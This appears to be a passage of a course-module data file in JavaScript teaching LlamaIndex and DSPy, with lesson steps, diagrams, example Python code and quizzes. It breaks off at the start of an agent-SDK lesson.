// Module 29 · Beyond LangChain
// Library versions reflected here (checked 2026-12-05): llama-index-core 0.14, dspy 3.3, openai-agents 0.26,
// claude-agent-sdk 0.2, pydantic-ai 2.x, instructor 1.15, crewai 1.15, autogen-agentchat 0.7 (maintenance mode).
export default {
'llamaindex': {
  min: 12,
  learn: ['Describe LlamaIndex’s data-first model: Documents, Nodes, Indexes', 'Build a query engine and explain retrievers, postprocessors and response synthesis', 'Choose a response mode (compact, refine, tree_summarize)', 'Turn a query engine into an agent tool and know what Workflows are', 'Decide when LlamaIndex fits better than LangChain, and when neither is needed'],
  met: ['Docs', 'Chunks', 'Top-k', 'Grounded'],
  nodes: {
    a: { x: 120, y: 75, w: 190, l: 'Documents', i: 'doc', sub: 'files, pages, rows' },
    b: { x: 370, y: 75, w: 190, l: 'Node parser', i: 'cut', sub: 'split into Nodes' },
    c: { x: 620, y: 75, w: 190, l: 'Index', i: 'db', sub: 'VectorStoreIndex' },
    d: { x: 870, y: 75, w: 190, l: 'Storage', i: 'folder', sub: 'persist / vector DB' },
    e: { x: 120, y: 205, w: 190, l: 'Question', i: 'user', sub: 'user query' },
    f: { x: 370, y: 205, w: 190, l: 'Retriever', i: 'search', sub: 'top-k Nodes' },
    g: { x: 620, y: 205, w: 190, l: 'Postprocessors', i: 'filter', sub: 'cutoff, rerank' },
    h: { x: 870, y: 205, w: 190, l: 'Synthesizer', i: 'llm', sub: 'writes the answer' },
    note: { k: 'text', x: 250, y: 395, w: 460, l: 'IDEA', t: '—' },
    out: { k: 'text', x: 750, y: 395, w: 460, l: 'OUTPUT', t: '—' },
  },
  steps: [
    { tag: 'SETUP', n: 'The job', h: 'A company handbook nobody can search',
      p: ['An HR team has 2,000 PDFs: policies, benefits guides, country addenda. Employees ask the same questions every day. You are asked to build a question-answering bot over them.', 'You already know how to do this with LangChain (Module 14). LlamaIndex is the other library interviewers ask about for this job. It was built around one idea: **your data comes first**.'],
      c: ['key', 'LlamaIndex is a data framework for LLM apps: loading, indexing and querying your own data is its core; agents sit on top.'],
      show: ['a', 'e', 'note'], o: { note: { l: 'GOAL', t: '2,000 HR PDFs → answer "How many days of parental leave in India?" with the source page.' } }, f: [['e', 'a', 'dim', 'search?']], m: ['2,000', '—', '—', '—'] },
    { tag: 'CONCEPT', n: 'Documents & Nodes', h: 'Documents go in, Nodes come out',
      p: ['A **Document** is one loaded source (a PDF, a web page, a database row) with text and metadata. `SimpleDirectoryReader("./handbook").load_data()` reads a folder and picks a parser by file type.', 'A **node parser** splits Documents into **Nodes**: chunks that keep their metadata (file name, page) and links to neighbours. `SentenceSplitter(chunk_size=512, chunk_overlap=50)` splits on sentence boundaries; the default is 1,024 tokens with 200 overlap.'],
      c: ['tip', 'Node = chunk + metadata + relationships. Those relationships let later steps fetch the previous or next chunk.'],
      add: ['b'], o: { note: { l: 'NODE', t: 'text: "Employees in India receive 26 weeks of paid…"\nmetadata: {file_name: leave_india.pdf, page: 4}\nrelationships: prev → node_311, next → node_313' } }, f: [['a', 'b', 'good', 'parse']], m: ['2,000', '41,000', '—', '—'] },
    { tag: 'CONCEPT', n: 'Index', h: 'An index makes Nodes findable',
      p: ['`VectorStoreIndex.from_documents(docs)` parses, embeds every Node with `Settings.embed_model`, and stores the vectors. Other index types exist (keyword, summary, property graph), but the vector index is the one you will use 90% of the time.', '`Settings` is a global place to set the default LLM, embedding model and chunk size, so you don’t pass them to every call.'],
      c: ['tip', 'Persist the index (`index.storage_context.persist("./storage")`) or point it at a real vector DB; re-embedding 41,000 chunks on every start is slow and costs money.'],
      add: ['c', 'd'], o: { note: { l: 'INDEXING', t: '41,000 Nodes × text-embedding-3-small\n≈ 20M tokens ≈ $0.40, about 6 minutes once' } }, f: [['a', 'b', 'good'], ['b', 'c', 'good', 'embed'], ['c', 'd', 'acc2', 'persist']], m: ['2,000', '41,000', '—', '—'] },
    { tag: 'SOLUTION', n: 'Query engine', h: 'A query engine: retrieve, filter, synthesise',
      p: ['`index.as_query_engine(similarity_top_k=5)` returns a **query engine**, the core LlamaIndex abstraction. It runs three stages: a **retriever** fetches the top-k Nodes, **node postprocessors** filter or rerank them, and a **response synthesizer** asks the LLM to answer from them.', 'The response object carries `response` (the text) and `source_nodes` (what was used), so citations come for free.'],
      c: ['key', 'Query engine = retriever + postprocessors + synthesizer. You can swap any stage without touching the others.'],
      show: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'out'], o: { note: { t: '' }, out: { l: 'ANSWER', t: '26 weeks of paid parental leave (birth parent).\nsource: leave_india.pdf p.4' } }, f: [['e', 'f', 'acc2'], ['c', 'f', 'good', 'top-5'], ['f', 'g', 'good'], ['g', 'h', 'good'], ['h', 'out', 'good']], m: ['2,000', '41,000', '5', 'yes'] },
    { tag: 'CONCEPT', n: 'Response modes', h: 'How the synthesizer uses the chunks',
      p: ['`response_mode` decides how retrieved text reaches the LLM. **compact** (the default) packs as many chunks as fit into each prompt, so usually one call. **refine** answers from chunk 1, then improves the answer with each next chunk: more calls, more careful. **tree_summarize** summarises groups of chunks, then summarises the summaries: good for "summarise everything about X".', 'Pick by question type, not by habit.'],
      c: ['tip', 'Fact lookups → compact. Long, nuanced answers over many chunks → refine. Summaries over dozens of chunks → tree_summarize.'],
      show: ['e', 'f', 'g', 'h', 'note', 'out'], o: { h: { sub: 'response_mode' }, note: { l: 'MODES', t: 'compact: stuff chunks, ~1 call\nrefine: 1 call per chunk, improves answer\ntree_summarize: summarise, then summarise again' }, out: { l: 'CALLS FOR 5 CHUNKS', t: 'compact ≈ 1 · refine = 5 · tree_summarize ≈ 2' } }, f: [['g', 'h', 'acc2', '5 chunks'], ['h', 'out', 'good']], m: ['2,000', '41,000', '5', 'yes'] },
    { tag: 'CASE', n: 'Tuning case', h: 'Case: from 64% to 88% correct',
      p: ['Illustrative numbers from an eval set of 150 real employee questions. The first version (defaults, top-2) answered 64% correctly; most misses were the right policy from the wrong country.', 'Three changes fixed most of it: put `country` in each Node’s metadata and filter on it, raise top-k to 8 then rerank to 4, and drop chunks under a 0.5 similarity cutoff so the bot says "I don’t know" instead of guessing.'],
      c: ['key', 'Most RAG gains come from metadata and retrieval settings, not from the framework you picked.'],
      table: [['Version', 'Correct', 'Wrong country', 'Latency'], ['Defaults, top-2', '64%', '19%', '1.6 s'], ['+ country metadata filter', '79%', '3%', '1.6 s'], ['+ top-8 → rerank to 4', '86%', '3%', '2.1 s'], ['+ cutoff 0.5 ("don’t know")', '88%', '2%', '2.1 s']],
      o: { g: { s: 'good', sub: 'rerank 8 → 4, cutoff 0.5' }, note: { l: 'FILTER', t: 'MetadataFilters: country == "IN"' }, out: { s: 'good', t: '150 eval questions: 64% → 88% correct' } }, f: [['e', 'f', 'acc2', 'country=IN'], ['f', 'g', 'good', '8'], ['g', 'h', 'good', '4']], m: ['2,000', '41,000', '8 → 4', '88%'] },
    { tag: 'PROBLEM', n: 'Failure modes', h: 'Where LlamaIndex projects go wrong',
      p: ['**Bad parsing**: tables and two-column PDFs come out scrambled, and no retriever can fix scrambled text. Layout-aware parsers (LlamaParse, Docling, Unstructured) help on hard files.', '**Hidden defaults**: chunk size, top-k and the answer prompt are set for you; ship them untested and you inherit someone else’s guesses. **Version churn**: integrations live in separate `llama-index-*` packages; pin them together, because a mismatched pair fails at import time.'],
      c: ['warn', 'If the answer is wrong, print `source_nodes` first. Wrong chunks = retrieval problem; right chunks, wrong answer = prompt or model problem.'],
      add: ['a', 'b'], o: { b: { s: 'bad', sub: 'tables scrambled' }, g: { s: '' }, note: { l: 'CHECKLIST', t: '1. Look at parsed text for 10 hard files\n2. Print source_nodes for wrong answers\n3. Pin llama-index-core + integrations' }, out: { s: 'bad', l: 'WRONG ANSWER', t: '"Leave is 26 days" (table row mis-read)' } }, f: [['a', 'b', 'bad', 'PDF table'], ['h', 'out', 'bad']], d: ['- Garbage in, garbage out'], m: ['2,000', '41,000', '4', '!no'] },
    { tag: 'SOLUTION', n: 'Agents & Workflows', h: 'From query engine to agent, and Workflows underneath',
      p: ['Wrap a query engine as a tool with `QueryEngineTool.from_defaults(query_engine=qe, name="handbook", description=…)`, give it to a `FunctionAgent`, and the agent decides when to search the handbook, perhaps alongside a "book leave" tool.', 'Underneath sit **Workflows**: event-driven classes where each `@step` method receives one event type and returns the next (`StartEvent` → … → `StopEvent`). `AgentWorkflow` lets several agents hand off to each other. This is LlamaIndex’s answer to LangGraph.'],
      c: ['tip', 'Workflows are steps connected by typed events; LangGraph is nodes connected by edges over shared state. Same goal, different shape.'],
      show: ['e', 'f', 'h', 'c', 'g', 'note', 'out'], o: { b: { s: '' }, f: { l: 'FunctionAgent', i: 'brain', sub: 'picks a tool' }, g: { l: 'book_leave', i: 'tool', sub: 'HR system API' }, c: { l: 'handbook tool', i: 'search', sub: 'QueryEngineTool' }, h: { l: 'Workflow', i: 'route', sub: '@step + events' }, note: { l: 'WORKFLOW', t: 'StartEvent → retrieve → RetrievedEvent\n→ answer → StopEvent(result)' }, out: { s: 'good', l: 'AGENT', t: 'Q: "Book 3 days off next week"\n→ handbook (policy) → book_leave(3 days)' } }, f: [['e', 'f', 'acc2'], ['f', 'c', 'good', 'tool'], ['f', 'g', 'good', 'tool'], ['f', 'h', 'dim', 'runs on']], m: ['2,000', '41,000', '4', 'yes'] },
    { tag: 'CONCEPT', n: 'vs LangChain', h: 'LlamaIndex or LangChain?',
      p: ['They overlap heavily today: both load data, both index, both build agents. The difference is the centre of gravity. LlamaIndex goes deeper on **ingestion and retrieval** (many index types, node relationships, parsing, response synthesis). LangChain/LangGraph goes deeper on **agent control flow** (state, checkpoints, human-in-the-loop) and has the larger integration ecosystem.', 'Teams often mix them: LlamaIndex for the retrieval layer, exposed as a tool to a LangGraph agent.'],
      c: ['key', 'Interview answer: "Retrieval-heavy, document-heavy → LlamaIndex. Long-running, stateful agents → LangGraph. Both is fine."'],
      table: [['', 'LlamaIndex', 'LangChain / LangGraph'], ['Centre', 'Data: parse, index, retrieve', 'Control flow: chains, graphs'], ['Core unit', 'Query engine', 'Runnable / graph node'], ['Orchestration', 'Workflows (events)', 'StateGraph (state + edges)'], ['Strength', 'Advanced retrieval out of the box', 'Persistence, HITL, ecosystem']],
      show: ['a', 'c', 'f', 'h', 'note', 'out'], o: { f: { l: 'Retriever', i: 'search', sub: 'top-k Nodes' }, c: { l: 'LlamaIndex', i: 'db', sub: 'retrieval layer' }, h: { l: 'LangGraph agent', i: 'graph', sub: 'control flow' }, note: { l: 'MIX', t: 'LlamaIndex query engine → exposed as a tool\n→ called by a LangGraph agent' }, out: { s: '', l: 'RULE', t: 'Choose by the hard part of your app.' } }, f: [['a', 'c', 'good'], ['c', 'f', 'good'], ['f', 'h', 'acc2', 'as a tool']], m: ['—', '—', '—', '—'] },
    { tag: 'CONCEPT', n: 'When not to', h: 'When not to use LlamaIndex',
      p: ['If your "documents" are 30 FAQ entries, put them in the prompt; no index needed. If you already have a search engine (Elasticsearch, a vector DB with hybrid search), calling it directly from 40 lines of code may be simpler than adopting a framework.', 'And if your app is mostly tool-calling with little retrieval, LlamaIndex’s strengths go unused.'],
      c: ['warn', 'A framework you use 5% of is mostly upgrade risk.'],
      show: ['a', 'e', 'h', 'note', 'out'], o: { a: { l: '30 FAQs', sub: '6k tokens total' }, h: { l: 'LLM', i: 'llm', sub: 'FAQs in the prompt' }, note: { l: 'SKIP IT IF', t: '• whole corpus fits in context\n• you already run a search engine\n• the app is mostly tools, little retrieval' }, out: { s: 'good', l: 'SIMPLER', t: 'prompt = FAQs + question → answer' } }, f: [['a', 'h', 'good', 'in prompt'], ['e', 'h', 'acc2'], ['h', 'out', 'good']], m: ['30', '0', '—', 'yes'] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: LlamaIndex',
      table: [['Piece', 'What it does', 'Key API'], ['Document / Node', 'Loaded source / chunk + metadata', 'SimpleDirectoryReader, SentenceSplitter'], ['Index', 'Makes Nodes searchable', 'VectorStoreIndex.from_documents'], ['Query engine', 'Retrieve → postprocess → synthesise', 'index.as_query_engine(...)'], ['Response mode', 'How chunks reach the LLM', 'compact, refine, tree_summarize'], ['Agents / Workflows', 'Tools and event-driven steps', 'FunctionAgent, Workflow, @step']],
      c: ['tip', 'Interview line: "LlamaIndex is data-first: Documents → Nodes → Index → Query engine, with agents and Workflows on top."'],
      show: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'out'], o: { a: { l: 'Documents', sub: 'files, pages, rows' }, b: { s: '' }, c: { l: 'Index', i: 'db', sub: 'VectorStoreIndex' }, f: { l: 'Retriever', i: 'search', sub: 'top-k Nodes' }, g: { l: 'Postprocessors', i: 'filter', sub: 'cutoff, rerank', s: '' }, h: { l: 'Synthesizer', i: 'llm', sub: 'writes the answer' }, out: { s: 'good', l: 'PIPELINE', t: 'load → parse → index → retrieve → filter → answer' } }, f: [['a', 'b', 'good'], ['b', 'c', 'good'], ['c', 'd', 'acc2'], ['e', 'f', 'acc2'], ['c', 'f', 'good'], ['f', 'g', 'good'], ['g', 'h', 'good'], ['h', 'out', 'good']], m: ['2,000', '41,000', '4', '88%'] },
  ],
  code: { title: 'LLAMAINDEX · llama-index-core 0.14', src: `# pip install llama-index-core llama-index-llms-openai llama-index-embeddings-openai
from llama_index.core import SimpleDirectoryReader, VectorStoreIndex, Settings
from llama_index.core.node_parser import SentenceSplitter
from llama_index.core.postprocessor import SimilarityPostprocessor
from llama_index.core.tools import QueryEngineTool
from llama_index.core.agent.workflow import FunctionAgent
from llama_index.llms.openai import OpenAI
from llama_index.embeddings.openai import OpenAIEmbedding

Settings.llm = OpenAI(model="gpt-5-mini")
Settings.embed_model = OpenAIEmbedding(model="text-embedding-3-small")

docs = SimpleDirectoryReader("./handbook").load_data()
index = VectorStoreIndex.from_documents(
    docs, transformations=[SentenceSplitter(chunk_size=512, chunk_overlap=50)])
index.storage_context.persist("./storage")          # reload later with load_index_from_storage

qe = index.as_query_engine(
    similarity_top_k=5, response_mode="compact",
    node_postprocessors=[SimilarityPostprocessor(similarity_cutoff=0.5)])
resp = qe.query("How many days of parental leave in India?")
print(resp.response, [n.node.metadata["file_name"] for n in resp.source_nodes])

tool = QueryEngineTool.from_defaults(query_engine=qe, name="handbook",
                                     description="Answers HR policy questions")
agent = FunctionAgent(tools=[tool], system_prompt="Answer from the handbook; cite files.")
answer = await agent.run(user_msg="Can I carry over unused leave?")` },
  quiz: [
    ['In LlamaIndex, what is a Node?', ['A server in the cluster', 'A chunk of a Document with metadata and links to neighbours', 'A graph node in a Workflow'], 1, 'Node parsers split Documents into Nodes that keep metadata and relationships.'],
    ['You need a summary of everything the handbook says about travel, across 40 chunks. Which response mode fits best?', ['compact', 'tree_summarize', 'no_text'], 1, 'tree_summarize summarises groups of chunks, then summarises those summaries.'],
    ['Your bot gives a wrong answer. What should you check first?', ['Switch to a bigger model', 'The source_nodes: were the right chunks retrieved?', 'Increase temperature'], 1, 'Separate retrieval failures from generation failures before changing anything.'],
  ],
},

'dspy': {
  min: 12,
  learn: ['Explain DSPy’s idea: declare what you want, let an optimiser write the prompt', 'Write signatures and use modules (Predict, ChainOfThought, ReAct)', 'Write a metric and evaluate a program', 'Explain what BootstrapFewShot, MIPROv2 and GEPA optimise', 'Know when DSPy is worth it and when hand-written prompts are better'],
  met: ['Accuracy', 'Prompt', 'Examples', 'Opt. cost'],
  nodes: {
    a: { x: 120, y: 75, w: 190, l: 'Signature', i: 'doc', sub: 'inputs → outputs' },
    b: { x: 370, y: 75, w: 190, l: 'Module', i: 'layers', sub: 'Predict / CoT' },
    c: { x: 620, y: 75, w: 190, l: 'LM', i: 'llm', sub: 'dspy.LM(...)' },
    d: { x: 870, y: 75, w: 190, l: 'Prediction', i: 'check', sub: 'typed fields' },
    e: { x: 120, y: 205, w: 190, l: 'Trainset', i: 'grid', sub: 'labelled examples' },
    f: { x: 370, y: 205, w: 190, l: 'Metric', i: 'scale', sub: 'score(gold, pred)' },
    g: { x: 620, y: 205, w: 190, l: 'Optimizer', i: 'gear', sub: 'compile()' },
    h: { x: 870, y: 205, w: 190, l: 'Compiled program', i: 'flag', sub: 'saved as JSON' },
    note: { k: 'text', x: 250, y: 395, w: 460, l: 'IDEA', t: '—' },
    out: { k: 'text', x: 750, y: 395, w: 460, l: 'PROMPT', t: '—' },
  },
  steps: [
    { tag: 'SETUP', n: 'The job', h: 'A ticket router stuck at 62%',
      p: ['A support team wants every incoming ticket routed to **billing**, **tech** or **sales**. An engineer wrote a careful prompt and tuned it by hand for two days. Accuracy on 200 labelled tickets: 62%.', 'Every edit fixes some tickets and breaks others. When the company switches model, the prompt has to be re-tuned from scratch.'],
      c: ['key', 'Hand-tuning a prompt is guesswork with no gradient. DSPy turns it into an optimisation problem.'],
      show: ['c', 'd', 'out'], o: { out: { l: 'HAND-WRITTEN PROMPT', t: 'You are a support triage expert. Read the ticket carefully.\nIf it mentions invoices or refunds, say billing…\n(80 lines, edited 40 times)' } }, f: [['c', 'd', 'bad', '62%']], m: ['62%', '80 lines', '0', '—'] },
    { tag: 'CONCEPT', n: 'Signatures', h: 'Say what goes in and what comes out',
      p: ['In DSPy (Stanford, version 3.3) you don’t write the prompt. You write a **signature**: the input and output fields, with types and a short docstring. Inline form: `"ticket -> team"`. Class form uses `dspy.InputField()` and `dspy.OutputField()`, and a `Literal["billing", "tech", "sales"]` type limits the answer to those three.', 'DSPy turns the signature into a prompt and parses the reply back into typed fields.'],
      c: ['tip', 'Signature = the contract. The prompt text becomes an implementation detail that DSPy owns.'],
      show: ['a', 'c', 'd', 'note'], o: { note: { l: 'SIGNATURE', t: 'class Triage(dspy.Signature):\n    """Route a support ticket to the right team."""\n    ticket: str = dspy.InputField()\n    team: Literal["billing","tech","sales"] = dspy.OutputField()' } }, f: [['a', 'c', 'acc2', 'becomes a prompt'], ['c', 'd', 'good']], m: ['?', '0 lines', '0', '—'] },
    { tag: 'CONCEPT', n: 'Modules', h: 'Modules decide how the LM is asked',
      p: ['A **module** wraps a signature with a strategy. `dspy.Predict(Triage)` asks directly. `dspy.ChainOfThought(Triage)` adds a `reasoning` field before the answer. `dspy.ReAct(Sig, tools=[…])` runs a tool-using loop.', 'Modules compose like PyTorch layers: a custom `dspy.Module` with a `forward()` can call a retriever, then a ChainOfThought, then a check. Configure the model once with `dspy.configure(lm=dspy.LM("openai/gpt-5-mini"))`.'],
      c: ['tip', 'Swap Predict for ChainOfThought with one line; the signature stays the same.'],
      add: ['b'], o: { note: { l: 'PROGRAM', t: 'triage = dspy.ChainOfThought(Triage)\npred = triage(ticket="I was charged twice")\npred.reasoning, pred.team  →  "…", "billing"' } }, f: [['a', 'b', 'good'], ['b', 'c', 'acc2'], ['c', 'd', 'good', 'team=billing']], m: ['66%', '0 lines', '0', '—'] },
    { tag: 'CONCEPT', n: 'Metric', h: 'A metric says what “good” means',
      p: ['To optimise, DSPy needs examples and a score. Examples are `dspy.Example(ticket=…, team=…).with_inputs("ticket")`. A **metric** is a plain Python function `metric(gold, pred, trace=None)` returning a number or bool: here, `gold.team == pred.team`.', '`dspy.Evaluate(devset=dev, metric=metric, num_threads=8)(program)` scores the program on held-out examples. This is the number you will move.'],
      c: ['key', 'No metric, no DSPy. If you can’t score an output in code (or with an LLM judge you trust), stop here.'],
      add: ['e', 'f', 'out'], o: { note: { l: 'DATA', t: '200 labelled tickets → 120 train / 80 dev\nmetric: exact match on team' }, out: { l: 'BASELINE', t: 'ChainOfThought, zero-shot: 66% on dev' } }, f: [['e', 'f', 'good'], ['d', 'f', 'acc2', 'pred'], ['f', 'out', 'good', 'score']], m: ['66%', 'auto', '0', '—'] },
    { tag: 'SOLUTION', n: 'Optimizers', h: 'Optimizers write the prompt for you',
      p: ['An **optimizer** (called a teleprompter in older docs) runs your program on the trainset and changes its prompts to raise the metric. **BootstrapFewShot** runs the program, keeps traces that scored well, and inserts them as few-shot demos. **MIPROv2** also proposes new instructions and searches combinations of instructions and demos.', '**GEPA** (added in DSPy 3.0) has a strong model read failures, reflect in plain language, and rewrite instructions. It often needs fewer runs.'],
      c: ['tip', 'Start with `dspy.MIPROv2(metric=metric, auto="light")`; move to GEPA when you can give textual feedback per example.'],
      add: ['g', 'h'], o: { g: { s: 'acc2', sub: 'MIPROv2(auto="light")' }, note: { l: 'COMPILE', t: 'tuned = dspy.MIPROv2(metric=exact, auto="light")\n        .compile(triage, trainset=train)\ntuned.save("triage.json")' } }, f: [['e', 'g', 'good', 'train'], ['f', 'g', 'good', 'score'], ['b', 'g', 'acc2', 'program'], ['g', 'h', 'good']], d: ['+ Prompt written by search'], m: ['…', 'searching', '4 demos', '~$3'] },
    { tag: 'CASE', n: 'Case numbers', h: 'Case: the router after optimisation',
      p: ['Illustrative run on the 80-ticket dev set. MIPROv2 "light" made about 300 LM calls on a small model during compile, costing around $3 and 12 minutes. The result: a new instruction plus 4 demos chosen from the trainset.', 'Then the company moved to a cheaper model. Instead of two days of re-tuning, they re-ran compile: 20 minutes, back to 80%.'],
      c: ['key', 'The asset is no longer the prompt; it is the program + metric + data. Prompts are regenerated per model.'],
      table: [['Version', 'Dev accuracy', 'Effort'], ['Hand-written prompt', '62%', '2 days'], ['ChainOfThought, zero-shot', '66%', '10 min'], ['+ BootstrapFewShot', '76%', '5 min compile'], ['+ MIPROv2 light', '81%', '12 min, ~$3'], ['New model, re-compiled', '80%', '20 min']],
      o: { h: { s: 'good' }, out: { s: 'good', l: 'RESULT', t: 'dev accuracy 66% → 81%\nre-compile on a new model: 20 min → 80%' } }, f: [['g', 'h', 'good'], ['h', 'out', 'good', '81%']], m: ['81%', 'generated', '4 demos', '~$3'] },
    { tag: 'CONCEPT', n: 'What changed', h: 'Look at what the optimizer produced',
      p: ['Always inspect the compiled program. `dspy.inspect_history(n=1)` prints the last prompt actually sent: the generated instruction, the chosen demos and the field format.', 'In this case the optimizer found what the human missed: tickets about **failed logins after a payment** belong to tech, and a demo showing exactly that fixed 9 dev errors.'],
      c: ['tip', 'Compiled programs are JSON. Commit them, diff them, and review them like code.'],
      show: ['b', 'c', 'h', 'note', 'out'], o: { h: { s: '' }, note: { l: 'INSTRUCTION (generated)', t: 'Decide which team owns the fix, not which topic is\nmentioned. Payment words with login failures → tech.' }, out: { s: '', l: 'DEMO 3 of 4', t: 'ticket: "Paid for Pro but can’t log in since"\nreasoning: access is broken, not the charge\nteam: tech' } }, f: [['h', 'b', 'good', 'loads'], ['b', 'c', 'acc2', 'prompt']], m: ['81%', '1 instruction + 4 demos', '4 demos', '—'] },
    { tag: 'PROBLEM', n: 'Failure modes', h: 'How DSPy projects fail',
      p: ['**Overfitting a tiny set**: 20 examples and an aggressive optimizer will learn quirks of those 20. Keep a dev set the optimizer never sees. **A weak metric**: if the metric rewards the wrong thing (length, keyword presence), the optimizer will find it and exploit it.', '**Loss of control**: legal or brand teams may need to approve the exact prompt text; a prompt regenerated on each compile is hard to sign off. **Cost surprises**: "heavy" settings can make thousands of calls.'],
      c: ['warn', 'An optimizer is only as honest as your metric. Read a sample of outputs, not just the score.'],
      add: ['e', 'f', 'g'], o: { f: { s: 'bad', sub: 'rewards wrong thing' }, g: { s: 'bad', sub: 'exploits the metric' }, note: { l: 'GUARDS', t: '• hold out a dev set\n• start with auto="light"\n• read 20 outputs after every compile' }, out: { s: 'bad', l: 'OVERFIT', t: 'train 97% · dev 71% (20 training examples)' } }, f: [['e', 'g', 'bad', '20 examples'], ['f', 'g', 'bad']], d: ['- Small data + weak metric'], m: ['!71%', 'generated', '4 demos', '!~$40'] },
    { tag: 'CONCEPT', n: 'When not to', h: 'When hand-written prompts are better',
      p: ['Skip DSPy for one-off scripts, for tasks with no labelled data and no reliable metric, and for creative writing where "good" is taste. Skip it when the exact prompt wording is regulated or must be approved word by word.', 'It shines on repeatable pipelines with clear success criteria: classification, extraction, multi-hop RAG, tool-using programs you will run thousands of times and re-target to new models.'],
      c: ['key', 'Rule of thumb: if you have 50+ labelled examples and a metric you trust, try DSPy. Otherwise write the prompt.'],
      show: ['a', 'e', 'f', 'note', 'out'], o: { f: { s: '', sub: 'score(gold, pred)' }, g: { s: '' }, note: { l: 'GOOD FIT', t: '• classification, extraction, RAG\n• 50+ labelled examples\n• metric in code or trusted judge\n• you switch models' }, out: { s: '', l: 'POOR FIT', t: '• no data, no metric\n• creative tone\n• prompt must be approved verbatim' } }, f: [['e', 'f', 'good', 'have both?']], m: ['—', '—', '50+', '—'] },
    { tag: 'CONCEPT', n: 'Interview angle', h: 'Explaining DSPy in an interview',
      p: ['Expect: "What is DSPy and why would you use it?" A good answer: "It treats prompts as parameters learned from data. I declare signatures and compose modules; an optimizer like MIPROv2 or GEPA searches instructions and few-shot demos against my metric. The win is reproducibility and easy re-targeting to new models."', 'Follow-up trap: "Does it fine-tune weights?" Mostly no: the common optimizers change prompts and demos. `BootstrapFinetune` exists for distilling into weights, but it is the exception.'],
      c: ['tip', 'Mention the three ingredients every time: program, metric, data.'],
      show: ['a', 'b', 'f', 'g', 'out'], o: { out: { s: 'good', l: 'ONE-LINER', t: 'Program + metric + data → optimizer → prompts\nthat are learned, saved and re-compiled per model.' } }, f: [['a', 'b', 'good'], ['b', 'g', 'acc2'], ['f', 'g', 'good']], m: ['—', '—', '—', '—'] },
    { tag: 'RECAP', n: 'Recap', h: 'Recap: DSPy',
      table: [['Piece', 'Role', 'Example'], ['Signature', 'Typed inputs → outputs', '"ticket -> team"'], ['Module', 'Strategy for asking the LM', 'Predict, ChainOfThought, ReAct'], ['Metric', 'Scores a prediction', 'gold.team == pred.team'], ['Optimizer', 'Searches prompts/demos', 'BootstrapFewShot, MIPROv2, GEPA'], ['Compiled program', 'Saved, versioned result', 'tuned.save("triage.json")']],
      c: ['tip', 'DSPy moves effort from editing prompts to building eval data, which you needed anyway.'],
      show: ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h'], o: { h: { s: 'good' } }, f: [['a', 'b', 'good'], ['b', 'c', 'acc2'], ['c', 'd', 'good'], ['e', 'g', 'good'], ['f', 'g', 'good'], ['g', 'h', 'good']], m: ['81%', 'learned', '4 demos', '~$3'] },
  ],
  code: { title: 'DSPY · dspy 3.3', src: `from typing import Literal
import dspy

dspy.configure(lm=dspy.LM("openai/gpt-5-mini"))

class Triage(dspy.Signature):
    """Route a support ticket to the team that owns the fix."""
    ticket: str = dspy.InputField()
    team: Literal["billing", "tech", "sales"] = dspy.OutputField()

triage = dspy.ChainOfThought(Triage)

train = [dspy.Example(ticket=t, team=y).with_inputs("ticket") for t, y in labelled[:120]]
dev   = [dspy.Example(ticket=t, team=y).with_inputs("ticket") for t, y in labelled[120:]]

def exact(gold, pred, trace=None):
    return gold.team == pred.team

evaluate = dspy.Evaluate(devset=dev, metric=exact, num_threads=8, display_progress=True)
evaluate(triage)                                     # baseline

tuned = dspy.MIPROv2(metric=exact, auto="light").compile(triage, trainset=train)
evaluate(tuned)                                      # after optimisation
tuned.save("triage.json")                            # commit and review this file
dspy.inspect_history(n=1)                            # see the prompt actually sent` },
  quiz: [
    ['What does a DSPy optimizer such as MIPROv2 mainly change?', ['The model’s weights', 'The instructions and few-shot demos in the prompts', 'The tokenizer'], 1, 'Common optimizers search prompt instructions and demos against your metric; weights stay fixed.'],
    ['Which ingredient is essential before DSPy can help?', ['A GPU', 'A metric you trust plus labelled examples', 'A vector database'], 1, 'Without a metric and data, the optimizer has nothing to optimise.'],
    ['Train accuracy 97%, dev accuracy 71% after compiling on 20 examples. Most likely cause?', ['The model is too small', 'Overfitting a tiny trainset', 'Temperature too low'], 1, 'Too few examples let the optimizer learn quirks; keep a held-out dev set and add data.'],
  ],
},

'agent-sdks': {
  min: 12,
  learn: ['Describe the OpenAI Agents SDK primitives: Agent, Runner, tools, handoffs, guardrails, sessions', 'Explain how a handoff differs from calling an agent as a tool', 'Describe the Claude Agent SDK: the Claude Code agent loop as a library, with built-in tools and permissions', 'Control what an SDK agent may do with allowed tools, permission modes and hooks', 'Choose between a vendor SDK, a graph framework and plain code'],
  met: ['Agents', 'Model calls', 'Guarded', 'Lock-in'],
  nodes: {
    a: { x: 120, y: 75, w: 190, l: 'Customer', i: 'user', sub: 'asks a question' },
    b: { x: 370, y: 75, w: 190, l: 'Runner', i: 'play', sub: 'runs the loop' },
    c: { x: 620, y: 75, w: 190, l: 'Triage agent', i: 'brain', sub: 'instructions + tools' },
    d: { x: 870, y: 75, w: 190, l: 'Refunds agent', i: 'dollar', sub: 'specialist' },
    e: { x: 120, y: 205, w: 190, l: 'Guardrail', i: 'shield', sub: 'checks input' },
    f: { x: 370, y: 205, w: 190, l: 'Session', i: 'db', sub: 'conversation memory' },
    g: { x: 620, y: 205, w: 190, l: 'order_status', i: 'tool', sub: '@function_tool' },
    h: { x: 870, y: 205, w: 190, l: 'Trace', i: 'chart', sub: 'every step logged' },
    note: { k: 'text', x: 250, y: 395, w: 460, l: 'IDEA', t: '—' },
    out: { k: 'text', x: 750, y: 395, w: 460, l: 'OUTPUT', t: '—' },
  },
  steps: [
    { tag: 'SETUP', n: 'Vendor SDKs', h: 'Model vendors now ship their own agent kits',
      p: ['Besides community frameworks, the model companies publish **agent SDKs**: OpenAI’s **Agents SDK** (`openai-agents`, version 0.26 at the time of writing) and Anthropic’s **Claude Agent SDK** (`claude-agent-sdk`, version 0.2). Both are thin, opinionated libraries for the agent loop from Module 06.', 'They solve the same problem differently. OpenAI’s gives you small primitives to compose; Anthropic’s gives you a complete, battle-tested agent (the one inside Claude Code) to configure.'],
      c: ['key', 'Two styles: assemble an agent from primitives (OpenAI) vs configure a ready-made agent harness (Claude).'],
